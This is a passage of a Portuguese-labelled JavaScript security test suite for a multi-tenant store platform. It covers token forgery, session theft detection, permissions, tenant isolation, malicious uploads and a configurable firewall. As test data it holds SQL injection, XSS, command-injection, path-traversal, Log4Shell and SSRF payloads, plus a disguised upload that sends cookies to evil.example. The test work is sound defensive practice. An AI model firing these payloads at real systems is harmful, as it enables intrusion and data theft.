    'perfil trocado para admin (assinatura original)': `${h}.${b64({ ...payload, role: 'PLATFORM_ADMIN', tid: null })}.${attSession.token.split('.')[2]}`,
    'assinado com chave inventada': sign(h, b64({ ...payload, role: 'PLATFORM_ADMIN' }), randomBytes(32)),
    'chave vazia': sign(h, b64({ ...payload, role: 'PLATFORM_ADMIN' }), ''),
    'lixo': 'abc.def.ghi',
  };
  for (const [label, tk] of Object.entries(forged)) {
    const r = await http('GET', '/api/admin/tenants', { token: tk });
    ok(r.status === 401, `${label}: 401`, `${label}: ${r.status}`);
  }
  const real = await http('GET', '/api/admin/tenants', { token: attSession.token });
  ok(real.status === 403, 'o token verdadeiro do atendente recebe 403 no painel da plataforma');
});

await test('Login e sessão', 'Rotas internas exigem login', 'autenticação obrigatória em toda rota da loja e da plataforma', async () => {
  const paths = ['/api/contracts', '/api/sellers', '/api/purchases', '/api/reports/bi', '/api/users', '/api/catalog/models', '/api/templates', '/api/admin/tenants', '/api/admin/security/overview', '/api/auth/me'];
  const bad = [];
  for (const p of paths) if ((await http('GET', p)).status !== 401) bad.push(p);
  ok(!bad.length, `${paths.length} rotas testadas sem token: todas 401`, `responderam sem login: ${bad.join(', ')}`);
});

await test('Login e sessão', 'Renovação de sessão exige cabeçalho anti-CSRF', 'x-requested-with obrigatório no refresh (navegador não envia em requisição de outro site)', async () => {
  const r = await refresh(attSession.cookie, false);
  ok(r.status === 401, `refresh sem o cabeçalho: ${r.status}`);
});

await test('Login e sessão', 'Sessão roubada é detectada e o invasor cai na hora', 'rotação do refresh token com detecção de reuso + corte imediato dos tokens de acesso', async () => {
  const s = await login(C.owner);
  const r1 = await refresh(s.cookie);
  ok(r1.status === 200 && !!r1.cookie && r1.cookie !== s.cookie, 'refresh legítimo troca o token (rotação)');
  const reuse = await refresh(s.cookie);
  ok(reuse.status === 401, `token antigo reapresentado (cenário de roubo): ${reuse.status}`);
  const r2 = await refresh(r1.cookie);
  ok(r2.status === 401, 'toda a família de tokens foi revogada (nem o token novo vale mais)');
  await sleep(50);
  const me2 = await http('GET', '/api/auth/me', { token: r1.token });
  ok(me2.status === 401, 'o token de acesso já emitido também caiu na hora (sem esperar os 15 min)');
  const audited = Number(scalar(`SELECT count(*) FROM audit_logs WHERE action = 'auth.refresh_reuse_detected' AND "createdAt" > now() - interval '2 minutes'`));
  ok(audited >= 1, 'alerta "Possível roubo de sessão" registrado na auditoria');
});

await test('Login e sessão', 'Sair invalida a sessão no servidor', 'logout revoga o refresh token no banco', async () => {
  const s = await login(C.att);
  await http('POST', '/api/auth/logout', { cookie: s.cookie });
  const r = await refresh(s.cookie);
  ok(r.status === 401, `refresh com o cookie de uma sessão encerrada: ${r.status}`);
  const alarms = Number(scalar(`SELECT count(*) FROM audit_logs WHERE action = 'auth.refresh_reuse_detected' AND "entityId" = '${s.user.id}' AND "createdAt" > now() - interval '20 seconds'`));
  ok(alarms === 0, 'sem falso alarme de roubo (cookie de sessão encerrada não é tratado como token roubado)');
});

await test('Login e sessão', 'Admin encerra as sessões de um usuário na hora', 'resposta a incidente pelo painel de segurança', async () => {
  const s = await login(C.att);
  ok((await http('GET', '/api/auth/me', { token: s.token })).status === 200, 'sessão do atendente ativa');
  const rv = await http('POST', `/api/admin/security/users/${s.user.id}/revoke-sessions`, { token: admin.token });
  ok(rv.status === 200, `admin encerrou ${rv.json?.sessions ?? 0} sessão(ões)`);
  ok((await http('GET', '/api/auth/me', { token: s.token })).status === 401, 'o token de acesso dele parou de funcionar na hora');
  ok((await refresh(s.cookie)).status === 401, 'e o refresh também');
});
resetMine();
await sleep(1100); // o corte de sessão vale para tokens emitidos até o segundo do corte
attSession = await login(C.att);
const owner = await login(C.owner);

/* ======== Permissões ======== */

await test('Permissões', 'Atendente não acessa funções de gestão', 'perfis hierárquicos checados na API (não só na tela)', async () => {
  const checks = [
    ['GET', '/api/users', undefined, 'listar usuários'],
    ['PUT', '/api/catalog/prices', { prices: [{ model: 'iPhone 11', basePrice: 1 }] }, 'alterar tabela de preços'],
    ['GET', '/api/purchases/export.csv', undefined, 'exportar aparelhos (CSV)'],
    ['POST', '/api/users', { name: 'Intruso Teste', email: `intruso-${RUN}@example.com`, role: 'ATTENDANT' }, 'criar usuário'],
    ['GET', '/api/admin/tenants', undefined, 'painel da plataforma'],
  ];
  for (const [m, p, b, label] of checks) {
    const r = await http(m, p, { token: attSession.token, body: b });
    ok(r.status === 403, `${label}: 403`, `${label}: ${r.status}`);
  }
});

await test('Permissões', 'Lojista não acessa o painel da plataforma', 'rotas /api/admin exigem Admin da plataforma', async () => {
  for (const [m, p, b] of [['GET', '/api/admin/tenants'], ['GET', '/api/admin/security/overview'], ['POST', '/api/admin/security/blocked-ips', { ip: '198.51.100.9', hours: 1, reason: 'teste' }], ['PATCH', `/api/admin/tenants/${owner.user.tenantId}`, { plan: 'REDE' }]]) {
    const r = await http(m, p, { token: owner.token, body: b });
    ok(r.status === 403, `${m} ${p}: 403`, `${m} ${p}: ${r.status}`);
  }
});

await test('Permissões', 'Ninguém se promove a administrador', 'perfil validado na API; não existe caminho para criar Admin da plataforma pela loja', async () => {
  const email = `promovido-${RUN}@example.com`;
  const r = await http('POST', '/api/users', { token: owner.token, body: { name: 'Tentativa Admin', email, role: 'PLATFORM_ADMIN' } });
  ok([400, 403].includes(r.status), `proprietária tentando criar Admin da plataforma: ${r.status}`);
  ok(scalar(`SELECT count(*) FROM users WHERE email = '${email}'`) === '0', 'nenhum usuário foi criado');
  const self = await http('PATCH', `/api/users/${owner.user.id}`, { token: owner.token, body: { role: 'PLATFORM_ADMIN' } });
  ok([400, 403, 404].includes(self.status), `proprietária tentando mudar o próprio perfil para admin: ${self.status}`);
});

let tenantB = null;
await test('Permissões', 'Uma loja não enxerga dados de outra (IDOR)', 'filtro por loja em toda rota + Row Level Security no banco', async () => {
  if (!ISOLATION) {
    note('SEC_ISOLATION=0: loja de teste não criada');
    return SKIP;
  }
  tenantB = await ensureTenantB();
  const b = await login(tenantB);
  ok(b.status === 200, `entrou como dona da loja de teste (${tenantB.email})`);
  const A = owner.token;
  const contract = (await http('GET', '/api/contracts?pageSize=5', { token: A })).json?.items?.find((c) => c.status === 'SIGNED') ?? (await http('GET', '/api/contracts?pageSize=1', { token: A })).json?.items?.[0];
  const purchase = (await http('GET', '/api/purchases?pageSize=1', { token: A })).json?.items?.[0];
  const seller = (await http('GET', '/api/sellers?pageSize=1', { token: A })).json?.items?.[0];
  if (!contract || !purchase || !seller) throw new Error('loja A sem dados para o teste');
  const sellerFull = (await http('GET', `/api/sellers/${seller.id}`, { token: A })).json;
  const probes = [
    ['GET', `/api/contracts/${contract.id}`, 'ver contrato'],
    ['GET', `/api/contracts/${contract.id}/pdf`, 'baixar PDF do contrato'],
    ['GET', `/api/contracts/${contract.id}/selfie`, 'ver selfie'],
    ['POST', `/api/contracts/${contract.id}/link`, 'gerar link de assinatura'],
    ['GET', `/api/purchases/${purchase.id}`, 'ver compra'],
    // Sem efeito mesmo se vazasse: mantém a situação atual (o teste não pode estragar dados reais).
    ['PATCH', `/api/purchases/${purchase.id}/status`, 'alterar situação da compra', { status: ['IN_STOCK', 'IN_REVIEW', 'SOLD'].includes(purchase.status) ? purchase.status : 'IN_STOCK' }],
    ['GET', `/api/sellers/${seller.id}`, 'ver dados do vendedor'],
    ['GET', `/api/sellers/by-cpf/${String(sellerFull?.cpf ?? '').replace(/\D/g, '')}`, 'buscar vendedor pelo CPF'],
  ];
  for (const [m, p, label, body] of probes) {
    const r = await http(m, p, { token: b.token, body: body ?? (m === 'POST' ? {} : undefined) });
    ok([400, 403, 404].includes(r.status), `${label} da outra loja: ${r.status}`, `${label} da outra loja: ${r.status} — VAZOU`);
  }
  const lists = await Promise.all(['/api/contracts', '/api/purchases', '/api/sellers'].map((p) => http('GET', `${p}?pageSize=100`, { token: b.token })));
  const leaked = lists.flatMap((l) => l.json?.items ?? []).filter((x) => [contract.id, purchase.id, seller.id].includes(x.id));
  ok(!leaked.length, 'listagens da loja de teste não trazem nada da outra loja');
  const still = await http('GET', `/api/purchases/${purchase.id}`, { token: A });
  ok((still.json?.status ?? still.json?.purchase?.status ?? purchase.status) === purchase.status, 'a compra da loja A continua igual');
});

/* ======== Entradas maliciosas ======== */

await test('Entradas maliciosas', 'SQL injection nas buscas não funciona', 'consultas parametrizadas (Prisma) + validação Zod', async () => {
  const payloads = ["' OR '1'='1", "%' OR 1=1 --", '1; DROP TABLE users; --', "' UNION SELECT \"passwordHash\" FROM users --", "\\'; SELECT pg_sleep(5); --"];
  let worst = 0;
  for (const p of ['/api/purchases', '/api/sellers', '/api/contracts']) {
    const base = (await http('GET', `${p}?q=${encodeURIComponent(`zz-nada-${RUN}`)}`, { token: owner.token })).json?.total ?? 0;
    for (const pl of payloads) {
      const t0 = Date.now();
      const r = await http('GET', `${p}?q=${encodeURIComponent(pl)}`, { token: owner.token });
      worst = Math.max(worst, Date.now() - t0);
      ok([200, 400].includes(r.status) && (r.status === 400 || (r.json?.total ?? 0) <= base), `${p} com ${JSON.stringify(pl)}: ${r.status}, ${r.json?.total ?? 0} resultado(s)`, `${p} com ${JSON.stringify(pl)}: ${r.status} ${r.text.slice(0, 80)}`);
    }
  }
  ok(worst < 4000, `nenhuma busca travou (pg_sleep não executou; mais lenta: ${worst} ms)`);
  ok(Number(scalar('SELECT count(*) FROM users')) > 0, 'tabela de usuários intacta');
});

await test('Entradas maliciosas', 'Corpo gigante, JSON quebrado e prototype pollution', 'limite de corpo de 1 MB e validação estrita', async () => {
  const big = await http('POST', '/api/auth/login', { raw: JSON.stringify({ email: 'a@b.com', password: 'x'.repeat(2_500_000) }), headers: { 'content-type': 'application/json' } });
  ok([413, 400].includes(big.status), `corpo de 2,5 MB: ${big.status}`);
  const broken = await http('POST', '/api/auth/login', { raw: '{"email":', headers: { 'content-type': 'application/json' } });
  ok(broken.status === 400 && !/SyntaxError|at JSON|node_modules/.test(broken.text), `JSON quebrado: ${broken.status} sem detalhes internos`);
  const proto = await http('POST', '/api/auth/login', { raw: `{"email":"proto-${RUN}@example.com","password":"x","__proto__":{"role":"PLATFORM_ADMIN"},"constructor":{"prototype":{"isAdmin":true}}}`, headers: { 'content-type': 'application/json' } });
  ok([400, 401].includes(proto.status) && !proto.json?.accessToken, `__proto__ e constructor injetados: ${proto.status}, sem efeito`);
});

await test('Entradas maliciosas', 'Erros não expõem detalhes internos', 'tratador de erros único: sem stack trace, SQL ou caminhos', async () => {
  const leaks = /prisma|stack|node_modules|SELECT |at [A-Za-z]+ \(|\/app\/|ECONN|Invalid `/i;
  for (const [p, label] of [['/api/contracts/nao-e-um-uuid', 'id inválido'], ['/api/purchases?page=-1&pageSize=9999', 'paginação inválida'], ['/api/rota-que-nao-existe', 'rota inexistente'], ['/api/contracts/00000000-0000-0000-0000-000000000000', 'registro inexistente']]) {
    const r = await http('GET', p, { token: owner.token });
    ok(r.status >= 400 && r.status < 500 && !leaks.test(r.text), `${label}: ${r.status} ${r.text.slice(0, 70)}`, `${label} vaza detalhes: ${r.text.slice(0, 160)}`);
  }
});

let signToken = null;
await test('Entradas maliciosas', 'Arquivo malicioso no lugar da selfie é recusado', 'tipo real conferido pelos bytes, limite de tamanho e de pixels, recodificação', async () => {
  const pending = (await http('GET', '/api/contracts?status=PENDING&pageSize=1', { token: owner.token })).json?.items?.[0];
  if (!pending) {
    note('nenhum contrato pendente para gerar link');
    return SKIP;
  }
  const link = await http('POST', `/api/contracts/${pending.id}/link`, { token: owner.token, body: {} });
  signToken = String(link.json?.signUrl ?? '').split('/').pop();
  ok(!!signToken, `link novo gerado para o contrato ${pending.number}`);
  const before = (await http('GET', `/api/public/sign/${signToken}`)).json;
  const tiny = Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg==', 'base64');
  const files = [
    ['HTML com script disfarçado de .jpg', Buffer.from('<html><script>fetch("//evil.example/"+document.cookie)</script></html>'), 'image/jpeg', 'selfie.jpg'],
    ['SVG com JavaScript', Buffer.from('<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"><script>alert(2)</script></svg>'), 'image/svg+xml', 'selfie.svg'],
    ['executável com extensão .png', Buffer.concat([Buffer.from('MZ'), randomBytes(4000)]), 'image/png', 'selfie.png'],
    ['imagem de 1×1 pixel', tiny, 'image/png', 'selfie.png'],
    ['arquivo de 7 MB', Buffer.concat([Buffer.from([0xff, 0xd8, 0xff, 0xe0]), randomBytes(7 * 1024 * 1024)]), 'image/jpeg', 'selfie.jpg'],
  ];
  for (const [label, buf, type, name] of files) {
    const fd = new FormData();
    fd.append('consent', 'true');
    fd.append('sessionId', `sec-${RUN}`);
    fd.append('selfie', new Blob([buf], { type }), name);
    const r = await http('POST', `/api/public/sign/${signToken}`, { form: fd });
    ok([400, 413, 422].includes(r.status), `${label}: ${r.status} ${r.json?.message ?? ''}`, `${label}: ${r.status} — ACEITO`);
  }
  const after = (await http('GET', `/api/public/sign/${signToken}`)).json;
  ok(after?.status === 'PENDING' && after?.attemptsLeft === before?.attemptsLeft, `contrato continua pendente e nenhuma tentativa de biometria foi gasta (${after?.attemptsLeft ?? '?'} restantes)`);
});

await test('Entradas maliciosas', 'Link de assinatura falso não revela nada', 'token de 256 bits guardado só como hash', async () => {
  const fake = randomBytes(32).toString('base64url');
  const r = await http('GET', `/api/public/sign/${fake}`);
  ok(r.status === 404, `token aleatório: ${r.status} (${r.json?.message ?? ''})`);
  const trav = await http('GET', `/api/public/sign/..%2F..%2Fetc%2Fpasswd`);
  ok(trav.status >= 400 && trav.status < 500 && !/root:|stack/.test(trav.text), `path traversal no token: ${trav.status}`);
  note('Com 2²⁵⁶ combinações possíveis, adivinhar um link é inviável mesmo sem limite por IP');
});

await test('Entradas maliciosas', 'Cadastro pelo site barra robôs e dados inválidos', 'campo-isca, tempo mínimo, CNPJ com dígito verificador, senha forte, aceite dos termos e limite por IP', async () => {
  const site = (await http('GET', '/api/public/site')).json;
  if (!site?.signupEnabled) {
    note('cadastro pelo site desligado no admin');
    return SKIP;
  }
  const base = { storeName: `Loja Robo ${RUN}`, cnpj: '11.222.333/0001-81', city: 'Fortaleza/CE', name: 'Robo Teste', phone: '85999990000', password: 'SenhaForte2026x', elapsedMs: 9000, acceptTerms: true };
  const before = Number(scalar(`SELECT count(*) FROM tenants`));
  const hp = await http('POST', '/api/public/signup', { body: { ...base, email: `robo1-${RUN}@example.com`, website: 'http://spam.example' } });
  const fast = await http('POST', '/api/public/signup', { body: { ...base, email: `robo2-${RUN}@example.com`, elapsedMs: 200 } });
  ok(hp.status === 202 && fast.status === 202, `robô com campo-isca e robô rápido demais recebem "ok" falso (${hp.status}, ${fast.status})`);
  ok(Number(scalar(`SELECT count(*) FROM tenants`)) === before, 'nenhuma loja foi criada pelos robôs');
  const cnpj = await http('POST', '/api/public/signup', { body: { ...base, email: `robo3-${RUN}@example.com`, cnpj: '11.111.111/1111-11' } });
  ok(cnpj.status === 400, `CNPJ falso: ${cnpj.status} ${cnpj.json?.message ?? ''}`);
  const weak = await http('POST', '/api/public/signup', { body: { ...base, email: `robo4-${RUN}@example.com`, password: '123456' } });
  ok(weak.status === 400, `senha fraca: ${weak.status}`);
  const { acceptTerms: _t, ...noTerms } = base;
  const terms = await http('POST', '/api/public/signup', { body: { ...noTerms, email: `robo6-${RUN}@example.com` } });
  ok(terms.status === 400, `sem aceite dos Termos e da Política de Privacidade (LGPD): ${terms.status}`);
  const s = [];
  for (let i = 0; i < 3; i++) s.push((await http('POST', '/api/public/signup', { body: { ...base, email: `robo5${i}-${RUN}@example.com`, cnpj: '00.000.000/0000-00' } })).status);
  ok(s.includes(429), `cadastros em sequência do mesmo IP são barrados (${statuses(s)})`, `sem limite de cadastros por IP (${statuses(s)})`);
});
resetMine();

/* ======== Defesas configuráveis ======== */

const D = (m, p, o = {}) => http(m, `/api/admin/defense${p}`, { token: admin.token, ...o });
const view = async () => (await D('GET', '')).json;
const initial = await view();
let saved = null;
async function saveCfg(mut, { code, testMinutes, reason = 'bateria de testes' } = {}) {
  const v = await view();
  const config = structuredClone(v.config);
  mut(config);
  return D('PUT', '/config', { body: { config, reason, baseVersion: v.meta.version, ...(code && { code }), ...(testMinutes && { testMinutes }) } });
}
const step = () => freshCode(C.admin.totp);
const ownerD = await login(C.owner);
const SEVERAL = { 'user-agent': 'Mozilla/5.0' };

await test('Defesas', 'Configuração recusa valores perigosos', 'limites mínimo e máximo em todo valor; nada que tranque ou abra tudo', async () => {
  const bad = [
    ['limite zero', (c) => { c.limits.ipPerMin = 0; }],
    ['faixa que pega a internet inteira', (c) => { c.protectedIps = [{ target: '0.0.0.0/0', note: 'tudo', until: null }]; }],
    ['trava de conta com 1.000 erros', (c) => { c.login.accountMaxFails = 1000; }],
    ['regra que bloqueia o site todo', (c) => { c.customRules = [{ id: 'tudo', name: 'tudo', mode: 'block', action: 'ban', when: { pathStarts: '/api/' }, until: null }]; }],
    ['modo inventado', (c) => { c.families.sqli = 'permitir'; }],
  ];
  for (const [n, mut] of bad) ok((await saveCfg(mut)).status === 400, `${n}: recusado`);
  const own = await D('POST', '/blocks', { body: { target: MYIP, hours: 1, reason: 'teste' } });
  ok(own.status === 400, `bloquear o próprio IP: recusado (${own.status})`);
  ok((await D('PUT', '/config', { body: { config: initial.config, reason: 'teste de conflito', baseVersion: 999999 } })).status === 409, 'mudança em cima de versão velha: recusada');
});

await test('Defesas', 'Afrouxar a defesa exige código novo do app', 'step-up com 2FA em toda mudança crítica, gravado na auditoria', async () => {
  for (const [n, mut] of [['desligar o firewall', (c) => { c.modules.waf = false; }], ['afrouxar a trava de login', (c) => { c.login.accountMaxFails = 50; }], ['IP protegido', (c) => { c.protectedIps = [{ target: '198.51.100.9', note: 'teste', until: null }]; }], ['desligar regra', (c) => { c.families.xss = 'off'; }]]) {
    const r = await saveCfg(mut);
    ok(r.status === 403 && r.json?.code === 'STEP_UP', `${n} sem código: ${r.status} ${r.json?.code ?? ''}`);
  }
  ok((await saveCfg((c) => { c.modules.waf = false; }, { code: '000000' })).status === 403, 'código errado: recusado');
  const o = await http('GET', '/api/admin/defense', { token: (await login(C.owner)).token });
  ok(o.status === 403, `lojista não vê as defesas (${o.status})`);
});

await test('Defesas', 'Regra nova observa antes de bloquear', 'em observação o ataque passa, mas fica registrado como "teria bloqueado"', async () => {
  const marker = `zz${RUN}`;
  const r = await http('GET', `/api/sellers?q=${encodeURIComponent(`${marker}{{7*7}}`)}`, { token: ownerD.token, headers: SEVERAL });
  ok(r.status === 200, `em observação não atrapalha ninguém (${r.status})`);
  await sleep(2600);
  const ev = (await D('GET', '/events?family=ssti&mode=observe')).json?.items ?? [];
  ok(ev.some((e) => e.path === '/api/sellers'), 'evento "teria bloqueado" aparece no diário');
  ok(!JSON.stringify(ev).includes(marker), 'o diário não guarda o que foi digitado na busca');
});

await test('Defesas', 'Firewall em bloqueio barra os ataques', 'OWASP Top 10 no endereço, corpo, cabeçalhos e iscas', async () => {
  const r = await saveCfg((c) => { for (const k of Object.keys(c.families)) if (c.families[k] === 'observe') c.families[k] = 'block'; });
  ok(r.status === 200, `todas as regras em bloqueio (${r.status} ${r.json?.message ?? ''})`);
  saved = r.json?.version;
  const attacks = ["' or 1=1--", '1 union select null', "'; drop table users", 'pg_sleep(9)', '<script>alert(1)</script>', '<img src=x onerror=alert(1)>', 'javascript:alert(1)', '../../../etc/passwd', '..%2f..%2fetc', '/etc/shadow', 'file:///etc/hosts', '; cat /etc/passwd', '$(id)', '| whoami', '{{7*7}}', '${7*7}', '${jndi:ldap://x/a}', '${lower:j}', 'http://169.254.169.254/', 'http://localhost:6379', 'gopher://127.0.0.1', '<!DOCTYPE a [<!ENTITY b "c">]>', 'rO0ABXNy', '__proto__', 'constructor.prototype', '[$ne]', 'a\u0000b', 'php://filter', 'http://[::1]/', "x' and sleep(5)#"];
  let url = 0, body = 0;
  for (const a of attacks) {
    if ((await http('GET', `/api/sellers?q=${encodeURIComponent(a)}`, { token: ownerD.token })).json?.code === 'BLOCKED') url++;
    if ((await http('POST', '/api/auth/login', { body: { email: 'x@example.com', outro: a, password: 'x' } })).json?.code === 'BLOCKED') body++;
  }
  ok(url === attacks.length, `${url} de ${attacks.length} barrados no endereço`);
  ok(body === attacks.length, `${body} de ${attacks.length} barrados no corpo`);
  const traps = ['/.env', '/.git/config', '/wp-login.php', '/wp-admin/', '/phpmyadmin/', '/x.php', '/backup.sql', '/.aws/credentials', '/api/.env', '/actuator/health'];
  const ts = [];
  for (const t of traps) ts.push((await http('GET', t)).json?.code);
  ok(ts.every((c) => c === 'BLOCKED'), `${ts.filter((c) => c === 'BLOCKED').length} de ${traps.length} iscas barradas (antes respondiam a página do site)`);
  const uas = ['sqlmap/1.8', 'Nikto/2.5', 'Nuclei', 'ffuf/2', 'gobuster', '${jndi:ldap://x}'];
  const us = [];
  for (const u of uas) us.push((await http('GET', '/api/public/site', { headers: { 'user-agent': u } })).json?.code);
  ok(us.every((c) => c === 'BLOCKED'), `${us.filter((c) => c === 'BLOCKED').length} de ${uas.length} ferramentas barradas`);
  const spoof = await http('GET', '/api/public/site', { headers: { 'x-original-uri': '/limpo', referer: '<script>' } });
  ok(spoof.json?.code === 'BLOCKED', 'cabeçalho interno forjado não engana o firewall');
  ok((await http('POST', '/api/auth/login', { raw: '{"__proto__":{"a":1},"email":"a@b.co","password":"x"}', headers: { 'content-type': 'application/json' } })).status >= 400, 'prototype pollution no JSON recusada');
});

await test('Defesas', 'Uso normal passa com o firewall em bloqueio', 'zero falso positivo com textos em português', async () => {
  const oks = ["O'Neil", "Joana D'Arc", 'select da Samsung', 'Av. Santos Dumont, 1500 - Sala 2 & 3', 'Loja Select & Cia', 'R$ 1.500,00 (à vista)', 'união e seleção', 'C:\\Fotos', '50% off', 'iOS; Android', '10 ou mais = desconto'];
  const st = [];
  for (const t of oks) st.push((await http('GET', `/api/sellers?q=${encodeURIComponent(t)}`, { token: ownerD.token })).status);
  ok(st.every((x) => x === 200), `buscas normais: ${statuses(st)}`);
  for (const u of ['/', '/termos', '/api/public/site', '/api/health', '/.well-known/security.txt']) ok((await http('GET', u)).status < 400, `${u} continua no ar`);
  const strange = await http('POST', '/api/auth/login', { body: { email: 'x@example.com', password: "' or 1=1-- <script>" } });
  ok(strange.status === 401, `senha com símbolos não é confundida com ataque (${strange.status})`);
  const v = await view();
  note(`firewall: média ${v.stats.wafMs.avg.toFixed(3)} ms, 99% em ${v.stats.wafMs.p99.toFixed(3)} ms (${v.stats.wafMs.samples} medições)`);
  ok(v.stats.wafMs.p99 < 1, 'abaixo de 1 ms por requisição');
});

await test('Defesas', 'Bloqueio automático com escada de reincidência', 'isca na primeira; prazo cresce a cada vez; IP protegido é imune', async () => {
  const r = await saveCfg((c) => { c.autoBlock.mode = 'block'; });
  ok(r.status === 200, `bloqueio automático ligado (${r.status})`);
  const ip = '203.0.113.200';
  const hits = [innerGet(ip, '/api/.env'), (await sleep(800), innerGet(ip, '/api/public/site'))];
  ok(hits[1] === 403, `IP que mexeu na isca fica fora de tudo (${statuses(hits)})`);
  const b1 = (await view()).blocks.find((b) => b.target === ip);
  ok(!!b1 && b1.auto, `bloqueio registrado: ${b1?.reason ?? 'não encontrado'}`);
  await D('POST', '/blocks/remove', { body: { target: ip } });
  ok(innerGet(ip, '/api/public/site') === 200, 'liberar pelo painel vale na hora');
  await sleep(100);
  innerGet(ip, '/api/.env');
  await sleep(800);
  const b2 = (await view()).blocks.find((b) => b.target === ip);
  const h = (b) => (b ? Math.round((new Date(b.until) - new Date(b.createdAt)) / 3.6e6) : 0);
  ok(h(b2) > h(b1), `reincidência: ${h(b1)} h → ${h(b2)} h`);
  const cidr = await D('POST', '/blocks', { body: { target: '198.51.100.0/24', hours: 1, reason: 'faixa de teste' } });
  ok(cidr.status === 200 && innerGet('198.51.100.77', '/api/public/site') === 403, 'bloqueio de faixa (CIDR) vale para todos da faixa');
  ok(innerGet('198.51.101.77', '/api/public/site') === 200, 'vizinho fora da faixa não é afetado');
});

await test('Defesas', 'Patch virtual e limite por IP', 'regra própria fecha um caminho na hora; janela deslizante em memória', async () => {
  const rule = { id: `patch-${RUN}`, name: 'Patch de teste', mode: 'block', action: 'block', when: { pathStarts: '/api/public/site' }, until: null };
  const sim = await D('POST', '/simulate', { body: { rule } });
  ok(sim.status === 200 && sim.json.hits > 0, `simulação contra requisições reais: ${sim.json?.hits} de ${sim.json?.total}`);
  ok((await saveCfg((c) => { c.customRules = [rule]; c.limits.mode = 'block'; c.limits.ipPerMin = 60; c.protectedIps = [{ target: MYIP, note: 'bateria', until: null }]; }, { code: await step() })).status === 200, 'patch virtual no ar (IP da equipe protegido do limite)');
  ok(innerGet('203.0.113.50', '/api/public/site') === 403, 'caminho fechado na hora');
  ok(innerGet('203.0.113.50', '/api/health') === 200, 'resto continua no ar');
  const script = 'for i in $(seq 1 75); do wget -q -S -O /dev/null --header "x-forwarded-for: 203.0.113.60" http://api:3333/api/nada 2>&1 | grep -o "HTTP/1.1 [0-9]*" | tail -1 | cut -d" " -f2; done';
  const out = dx('web', script).out.split('\n').map(Number);
  ok(out.slice(0, 55).every((x) => x === 404) && out.slice(-5).every((x) => x === 429), `limite de 60/min por IP: ${out.filter((x) => x === 404).length} passaram, ${out.filter((x) => x === 429).length} barradas`);
});

await test('Defesas', 'Mudança arriscada volta sozinha e versões podem ser restauradas', 'teste com reversão, confirmação, diferença e volta', async () => {
  const before = (await view()).meta.version;
  const r = await saveCfg((c) => { c.limits.ipPerMin = 900; c.limits.mode = 'observe'; c.customRules = []; }, { testMinutes: 2, code: await step() });
  ok(r.status === 200, `versão em teste criada (${r.status} ${r.json?.message ?? ''})`);
  scalar(`UPDATE security_configs SET "revertAt" = now() - interval '1 second' WHERE version = ${r.json?.version ?? 0}`);
  await sleep(7000);
  const v = await view();
  ok(v.meta.version > r.json.version && v.config.limits.ipPerMin === 60, `sem confirmação, voltou sozinha (versão ${v.meta.version}, criada por ${v.last?.author})`);
  const d = await D('GET', `/versions/${before}`);
  ok(d.status === 200 && Array.isArray(d.json?.changes), 'diferença entre versões disponível');
  const back = await D('POST', '/rollback', { body: { version: initial.meta.version, reason: 'fim da bateria', code: await step() } });
  ok(back.status === 200, `volta à versão inicial (${back.status} ${back.json?.message ?? ''})`);
  ok(Number(scalar(`SELECT count(*) FROM audit_logs WHERE action = 'security.config_changed' AND "createdAt" > now() - interval '10 minutes'`)) >= 5, 'cada mudança na auditoria com autor, motivo, antes e depois');
  ok(psql('SELECT 1 FROM security_blocks', 'aq_app').code !== 0 && psql("UPDATE security_events SET rule = 'x'", 'aq_system').code !== 0, 'lojas não leem as defesas; eventos não podem ser alterados');
});
resetMine();
scalar('DELETE FROM security_configs');
await sleep(6000);

await test('Login e sessão', 'Recuperação de senha não revela contas nem aceita link falso', 'resposta igual para e-mail existente e inexistente; link de 256 bits guardado só como hash, uso único, 30 min', async () => {
  const real = await http('POST', '/api/auth/forgot', { body: { email: C.att.email } });
  const fake = await http('POST', '/api/auth/forgot', { body: { email: `ninguem-${RUN}@example.com` } });
  ok(real.status === 200 && fake.status === 200 && real.text === fake.text, 'mesma resposta para conta que existe e que não existe');
  await sleep(1500);
  const rows = scalar(`SELECT count(*) || '|' || coalesce(min(length("tokenHash")), 0) || '|' || coalesce(bool_and(r."expiresAt" <= r."createdAt" + interval '31 minutes'), true) FROM password_resets r JOIN users u ON u.id = r."userId" WHERE u.email = '${C.att.email.toLowerCase()}' AND r."createdAt" > now() - interval '1 minute'`).split('|');
  if (rows[0] === '0') note('SMTP desligado neste ambiente: o pedido não foi gerado (o envio fica de fora)');
  else ok(rows[1] === '64' && rows[2] === 'true', `pedido gravado só como SHA-256, vencendo em até 30 min`);
  for (const t of ['x'.repeat(43), 'A'.repeat(43), "' or 1=1--aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"]) {
    const r = await http('POST', '/api/auth/reset', { body: { token: t, password: 'SenhaNova2026x' } });
    ok([400, 410].includes(r.status), `link inventado recusado (${r.status})`);
  }
  const burst = [];
  for (let i = 0; i < 6; i++) burst.push((await http('POST', '/api/auth/forgot', { body: { email: `rajada-${i}-${RUN}@example.com` } })).status);
  ok(burst.includes(429), `pedidos em rajada do mesmo IP são barrados (${statuses(burst)})`);
  resetMine();
});
resetMine();

await test('Permissões', 'Contrato assinado não se edita nem se exclui', 'prova da compra imutável; excluir só gestor; editar troca o link de assinatura', async () => {
  const ow = await login(C.owner);
  const at = await login(C.att);
  const tid = scalar(`SELECT tenant_id FROM users WHERE email = '${C.owner.email.toLowerCase()}'`);
  const signed = scalar(`SELECT id FROM contracts WHERE tenant_id = '${tid}' AND status = 'SIGNED' LIMIT 1`);
  if (signed) {
    const before = scalar(`SELECT "textSha256" FROM contracts WHERE id = '${signed}'`);
    const e = await http('PUT', `/api/contracts/${signed}/text`, { token: ow.token, body: { text: 'Texto trocado depois da assinatura. '.repeat(3) } });
    const d = await http('DELETE', `/api/contracts/${signed}`, { token: ow.token });
    ok(e.status === 409 && d.status === 409, `editar e excluir assinado: recusados (${e.status}, ${d.status})`);
    ok(scalar(`SELECT "textSha256" FROM contracts WHERE id = '${signed}'`) === before, 'texto e hash do assinado continuam iguais');
  } else note('sem contrato assinado neste ambiente');
  const pending = scalar(`SELECT id FROM contracts WHERE tenant_id = '${tid}' AND status = 'PENDING' ORDER BY "createdAt" LIMIT 1`);
  if (!pending) return note('sem contrato aguardando neste ambiente');
  const tok0 = scalar(`SELECT "signTokenHash" FROM contracts WHERE id = '${pending}'`);
